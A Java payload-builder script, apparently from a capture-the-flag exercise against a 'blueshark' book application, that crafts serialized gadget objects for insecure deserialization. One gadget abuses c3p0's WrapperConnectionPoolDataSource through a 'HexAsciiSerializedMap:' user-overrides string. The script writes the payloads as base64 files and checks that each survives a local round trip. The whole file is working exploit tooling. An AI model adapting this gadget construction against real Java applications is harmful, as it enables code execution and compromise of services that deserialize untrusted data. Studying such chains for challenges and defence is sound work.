import java.io.*;
import java.lang.reflect.*;
import java.nio.file.*;
import java.util.*;

public class Build {
    static byte[] ser(Object o) throws Exception {
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        ObjectOutputStream os = new ObjectOutputStream(bo);
        os.writeObject(o); os.close();
        return bo.toByteArray();
    }
    static String hex(byte[] b) { StringBuilder sb = new StringBuilder(); for (byte x : b) sb.append(String.format("%02x", x)); return sb.toString(); }
    static void w(String p, String s) throws Exception { Files.write(Paths.get(p), s.getBytes("UTF-8")); System.out.println("wrote " + p + " len=" + s.length()); }
    public static void main(String[] a) throws Exception {
        Class<?> sn = Class.forName("ctf.blueshark.book.ShelfNote");
        Object note = sn.getDeclaredConstructor().newInstance();
        byte[] cc = ser(note);
        w("work/p_cc_gadget.b64", Base64.getEncoder().encodeToString(cc));
        // verify round-trip locally
        Object back1 = new ObjectInputStream(new ByteArrayInputStream(cc)).readObject();
        System.out.println("cc roundtrip=" + back1.getClass().getName());

        HashMap<String,String> m = new HashMap<>();
        m.put("word", "c3p0#PoolBackedDataSource");
        byte[] inner = ser(m);
        Class<?> wc = Class.forName("com.mchange.v2.c3p0.WrapperConnectionPoolDataSource");
        Object ds = wc.getDeclaredConstructor().newInstance();
        wc.getMethod("setUserOverridesAsString", String.class).invoke(ds, "HexAsciiSerializedMap:" + hex(inner) + ";");
        System.out.println("local getUserOverrides=" + wc.getMethod("getUserOverrides").invoke(ds));
        byte[] rnd = ser(ds);
        // verify serialize->deserialize roundtrip
        Object ds2 = new ObjectInputStream(new ByteArrayInputStream(rnd)).readObject();
        System.out.println("random roundtrip getUserOverrides=" + ds2.getClass().getMethod("getUserOverrides").invoke(ds2));
        w("work/p_random_gadget.b64", Base64.getEncoder().encodeToString(rnd));
        System.out.println("cc=" + cc.length + " random=" + rnd.length);
    }
}